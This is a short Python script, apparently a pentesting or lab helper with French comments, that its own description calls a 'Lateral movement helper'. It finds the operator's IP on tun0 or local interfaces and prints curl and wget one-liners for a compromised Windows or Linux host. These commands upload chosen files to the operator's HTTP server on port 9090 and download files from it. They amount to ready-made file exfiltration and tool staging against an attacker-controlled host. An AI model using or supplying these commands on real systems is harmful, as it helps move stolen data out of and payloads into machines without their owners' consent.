#!/usr/bin/env python3

import argparse
import subprocess
import os
import sys


def get_ip(interface):
    try:
        result = subprocess.run(
            ["ip", "-4", "addr", "show", interface],
            capture_output=True,
            text=True
        )
        if result.returncode != 0:
            return None

        for line in result.stdout.splitlines():
            line = line.strip()
            if line.startswith("inet "):
                return line.split()[1].split("/")[0]
    except Exception:
        return None
    return None


def get_monip():
    interfaces_priority = ["tun0", "enp0s31f6", "wlp0s20f3"]

    for iface in interfaces_priority:
        ip = get_ip(iface)
        if ip:
            return ip

    print("[-] Aucune interface valide trouvée", file=sys.stderr)
    sys.exit(1)


def main():
    parser = argparse.ArgumentParser(description="Lateral movement helper")
    parser.add_argument("-o", "--os", required=True, choices=["win", "lin"])
    parser.add_argument("-a", "--action", required=True, choices=["upload", "download"])
    parser.add_argument("-f", "--file", required=True)

    args = parser.parse_args()

    monip = get_monip()
    file_path = args.file
    file_name = os.path.basename(file_path)

    if args.os == "win":
        if args.action == "upload":
            # Conversion en chemin Windows
            win_path = f"C:\\{file_name}"
            cmd = f'curl.exe http://{monip}:9090/upload -F "file=@{win_path}" -F "path=/workspace/"'
        elif args.action == "download":
            cmd = f'wget "http://{monip}:9090/{file_name}" -outfile "{file_name}"'

    elif args.os == "lin":
        if args.action == "upload":
            cmd = f'curl -F "file=@{file_path}" -F "path=/workspace" http://{monip}:9090/upload'
        elif args.action == "download":
            cmd = f'wget http://{monip}:9090/{file_name}'

    print(cmd)


if __name__ == "__main__":
    main()
